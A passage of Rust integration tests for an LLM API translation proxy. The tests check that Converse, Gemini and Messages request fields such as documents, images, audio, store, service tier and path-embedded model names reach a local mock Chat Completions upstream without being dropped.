        "POST /v1/messages HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut dump = String::new();
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_string(&mut dump);
    }
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("hi"),
        "dest Messages disable_parallel_tool_use follow-up must remap, got: {resp}"
    );
    assert!(
        !dump.contains("path: \"sampling.parallel_tool_calls\", action: Drop"),
        "--dump-loss must not Drop sampling.parallel_tool_calls, got: {dump}"
    );
}

#[test]
fn proxy_dest_converse_document_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = &buf[..n];
        let body_start = req
            .windows(4)
            .position(|w| w == b"\r\n\r\n")
            .map(|i| i + 4)
            .unwrap_or(req.len());
        let up: serde_json::Value =
            serde_json::from_slice(&req[body_start..]).expect("upstream json");
        let content = up
            .pointer("/messages/0/content")
            .and_then(serde_json::Value::as_array)
            .cloned()
            .unwrap_or_default();
        let file = content
            .iter()
            .find(|part| part.get("type").and_then(serde_json::Value::as_str) == Some("file"));
        let filename = file
            .and_then(|part| part.pointer("/file/filename"))
            .and_then(serde_json::Value::as_str);
        let file_data = file
            .and_then(|part| part.pointer("/file/file_data"))
            .and_then(serde_json::Value::as_str)
            .unwrap_or("");
        let got = file_data.as_bytes();
        let mut expected = Vec::from(*b"data:");
        expected.extend_from_slice(b"application/pdf");
        expected.extend_from_slice(b";base64,");
        expected.extend_from_slice(b"JVBERi0x");
        assert_eq!(
            filename,
            Some("note"),
            "dest Converse document filename must be note, got hex {}",
            got.iter()
                .take(48)
                .map(|b| format!("{b:02x}"))
                .collect::<String>()
        );
        assert!(
            got.starts_with(&expected),
            "dest Converse document file_data prefix mismatch: got hex {} want hex {}",
            got.iter()
                .take(expected.len() + 8)
                .map(|b| format!("{b:02x}"))
                .collect::<String>(),
            expected
                .iter()
                .map(|b| format!("{b:02x}"))
                .collect::<String>()
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-converse-document.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-converse-document"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "converse",
            "--profile",
            profile.to_str().expect("utf8"),
            "--dump-loss",
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"messages":[{"role":"user","content":[{"text":"summarize"},{"document":{"format":"pdf","name":"note","source":{"bytes":"JVBERi0x"}}}]}]}"#;
    let req = format!(
        "POST /model/amazon.nova-lite-v1:0/converse HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut dump = String::new();
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_string(&mut dump);
    }
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Converse document follow-up must remap, got: {resp}"
    );
    assert!(
        !dump.contains("part.document"),
        "--dump-loss must not Drop part.document, got: {dump}"
    );
}

#[test]
fn proxy_dest_converse_image_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = &buf[..n];
        let body_start = req
            .windows(4)
            .position(|w| w == b"\r\n\r\n")
            .map(|i| i + 4)
            .unwrap_or(req.len());
        let up: serde_json::Value =
            serde_json::from_slice(&req[body_start..]).expect("upstream json");
        let content = up
            .pointer("/messages/0/content")
            .and_then(serde_json::Value::as_array)
            .cloned()
            .unwrap_or_default();
        let image = content
            .iter()
            .find(|part| part.get("type").and_then(serde_json::Value::as_str) == Some("image_url"));
        let url = image
            .and_then(|part| part.pointer("/image_url/url"))
            .and_then(serde_json::Value::as_str)
            .unwrap_or("");
        let got = url.as_bytes();
        let mut expected = Vec::from(*b"data:");
        expected.extend_from_slice(b"image/png");
        expected.extend_from_slice(b";base64,");
        expected.extend_from_slice(b"iVBORw0KGgo");
        assert!(
            got.starts_with(&expected),
            "dest Converse image url prefix mismatch: got hex {} want hex {}",
            got.iter()
                .take(expected.len() + 8)
                .map(|b| format!("{b:02x}"))
                .collect::<String>(),
            expected
                .iter()
                .map(|b| format!("{b:02x}"))
                .collect::<String>()
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-converse-image.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-converse-image"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "converse",
            "--profile",
            profile.to_str().expect("utf8"),
            "--dump-loss",
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"messages":[{"role":"user","content":[{"text":"see"},{"image":{"format":"png","source":{"bytes":"iVBORw0KGgo"}}}]}]}"#;
    let req = format!(
        "POST /model/amazon.nova-lite-v1:0/converse HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut dump = String::new();
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_string(&mut dump);
    }
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Converse image follow-up must remap, got: {resp}"
    );
    assert!(
        !dump.contains("part.image") && !dump.contains("converse image"),
        "--dump-loss must not Drop dest Converse image, got: {dump}"
    );
}

#[test]
fn proxy_dest_converse_audio_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = &buf[..n];
        let body_start = req
            .windows(4)
            .position(|w| w == b"\r\n\r\n")
            .map(|i| i + 4)
            .unwrap_or(req.len());
        let up: serde_json::Value =
            serde_json::from_slice(&req[body_start..]).expect("upstream json");
        let content = up
            .pointer("/messages/0/content")
            .and_then(serde_json::Value::as_array)
            .cloned()
            .unwrap_or_default();
        let audio = content.iter().find(|part| {
            part.get("type").and_then(serde_json::Value::as_str) == Some("input_audio")
        });
        let data = audio
            .and_then(|part| part.pointer("/input_audio/data"))
            .and_then(serde_json::Value::as_str);
        let format = audio
            .and_then(|part| part.pointer("/input_audio/format"))
            .and_then(serde_json::Value::as_str);
        assert_eq!(
            data,
            Some("SUQz"),
            "dest Converse audio data must reach Chat input_audio, got {up}"
        );
        assert_eq!(
            format,
            Some("mp3"),
            "dest Converse audio format must reach Chat input_audio, got {up}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-converse-audio.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-converse-audio"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "converse",
            "--profile",
            profile.to_str().expect("utf8"),
            "--dump-loss",
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"messages":[{"role":"user","content":[{"text":"hear"},{"audio":{"format":"mp3","source":{"bytes":"SUQz"}}}]}]}"#;
    let req = format!(
        "POST /model/amazon.nova-lite-v1:0/converse HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut dump = String::new();
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_string(&mut dump);
    }
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Converse audio follow-up must remap, got: {resp}"
    );
    assert!(
        !dump.contains("part.audio"),
        "--dump-loss must not Drop part.audio, got: {dump}"
    );
}

#[test]
fn proxy_dest_gemini_json_mime_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"type\":\"json_object\"") && req.contains("response_format"),
            "dest Gemini responseMimeType application/json must reach Chat json_object, got: {req}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"{\"ok\":true}"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-gemini-json-mime.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-gemini-json-mime"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "gemini",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"contents":[{"role":"user","parts":[{"text":"hi"}]}],"generationConfig":{"responseMimeType":"application/json"}}"#;
    let req = format!(
        "POST /v1beta/models/gemini-2.5-flash:generateContent HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Gemini json mime follow-up must remap, got: {resp}"
    );
}

#[test]
fn proxy_dest_gemini_parameters_json_schema_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"city\"")
                && req.contains("\"parameters\"")
                && req.contains("get_weather"),
            "dest Gemini parametersJsonSchema must reach Chat tools[0].function.parameters, got: {req}"
        );
        assert!(
            !req.contains("\"properties\":{}"),
            "dest-only parametersJsonSchema must not remap as empty parameters, got: {req}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-gemini-parameters-json-schema.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-gemini-parameters-json-schema"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "gemini",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"contents":[{"role":"user","parts":[{"text":"weather"}]}],"tools":[{"functionDeclarations":[{"name":"get_weather","parametersJsonSchema":{"type":"object","properties":{"city":{"type":"string"}}}}]}]}"#;
    let req = format!(
        "POST /v1beta/models/gemini-2.5-flash:generateContent HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Gemini parametersJsonSchema follow-up must remap, got: {resp}"
    );
}

#[test]
fn proxy_dest_gemini_store_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"store\":false"),
            "dest Gemini store:false must reach Chat store, got: {req}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-gemini-store.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-gemini-store"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "gemini",
            "--profile",
            profile.to_str().expect("utf8"),
            "--dump-loss",
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"store":false,"contents":[{"role":"user","parts":[{"text":"hi"}]}]}"#;
    let req = format!(
        "POST /v1beta/models/gemini-2.5-flash:generateContent HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut dump = String::new();
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_string(&mut dump);
    }
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Gemini store follow-up must remap, got: {resp}"
    );
    assert!(
        !dump.contains("path: \"sampling.store\", action: Drop"),
        "--dump-loss must not Drop sampling.store, got: {dump}"
    );
}

#[test]
fn proxy_dest_gemini_service_tier_reaches_chat() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 16384];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"service_tier\":\"priority\""),
            "dest Gemini serviceTier must reach Chat service_tier, got: {req}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"ok"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-gemini-tier.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-gemini-tier"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "gemini",
            "--profile",
            profile.to_str().expect("utf8"),
            "--dump-loss",
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"serviceTier":"priority","contents":[{"role":"user","parts":[{"text":"hi"}]}]}"#;
    let req = format!(
        "POST /v1beta/models/gemini-2.5-flash:generateContent HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut dump = String::new();
    if let Some(mut err) = child.stderr.take() {
        let _ = err.read_to_string(&mut dump);
    }
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200") && resp.contains("ok"),
        "dest Gemini serviceTier follow-up must remap, got: {resp}"
    );
    assert!(
        !dump.contains("path: \"sampling.service_tier\", action: Drop"),
        "--dump-loss must not Drop sampling.service_tier, got: {dump}"
    );
}

#[test]
fn proxy_dest_messages_path_model_reaches_upstream() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"model\":\"claude-sonnet-4\""),
            "dest Messages Vertex path model must reach Chat upstream, got: {req}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"hi"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-messages-path.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-messages-path"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"max_tokens":16,"messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/projects/p/locations/us-east5/publishers/anthropic/models/claude-sonnet-4:rawPredict HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("HTTP/1.1 200"),
        "dest Messages path-model remap must return 200, got: {resp}"
    );
    assert!(
        resp.contains("\"text\":\"hi\""),
        "dest Messages must remap assistant text, got: {resp}"
    );
}

#[test]
fn proxy_dest_messages_stream_path_model_in_message_start() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"model\":\"claude-sonnet-4\""),
            "dest Messages stream path model must reach Chat upstream, got: {req}"
        );
        let body = concat!(
            "data: {\"id\":\"1\",\"object\":\"chat.completion.chunk\",\"choices\":[{\"index\":0,\"delta\":{\"content\":\"hi\"}}]}\n\n",
            "data: {\"id\":\"1\",\"object\":\"chat.completion.chunk\",\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}]}\n\n",
            "data: [DONE]\n\n",
        );
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-messages-stream-model.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-messages-stream-model"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"max_tokens":16,"messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/projects/p/locations/us-east5/publishers/anthropic/models/claude-sonnet-4:streamRawPredict HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("\"model\":\"claude-sonnet-4\""),
        "dest Messages stream message_start must use the path model, got: {resp}"
    );
    assert!(
        !resp.contains("\"model\":\"\""),
        "dest Messages stream must not emit an empty model, got: {resp}"
    );
}

#[test]
fn proxy_dest_messages_unary_path_model_in_body() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"model\":\"claude-sonnet-4\""),
            "dest Messages unary path model must reach Chat upstream, got: {req}"
        );
        let body = r#"{"id":"1","object":"chat.completion","choices":[{"index":0,"message":{"role":"assistant","content":"hi"},"finish_reason":"stop"}]}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "chat-from-messages-unary-model.toml",
        &format!(
            r#"
schema_version = 1
id = "chat-from-messages-unary-model"
wire = "chat-completions"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/chat/completions"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"max_tokens":16,"messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/projects/p/locations/us-east5/publishers/anthropic/models/claude-sonnet-4:rawPredict HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("\"model\":\"claude-sonnet-4\""),
        "dest Messages unary JSON must use the path model, got: {resp}"
    );
}

#[test]
fn proxy_dest_chat_azure_path_model_reaches_upstream() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(
            req.contains("\"model\":\"gpt-4o\""),
            "dest Chat Azure path model must reach Chat upstream, got: {req}"
        );
        assert!(
            !req.contains("\"model\":\"\""),
            "dest Chat Azure must not send an empty model, got: {req}"
        );
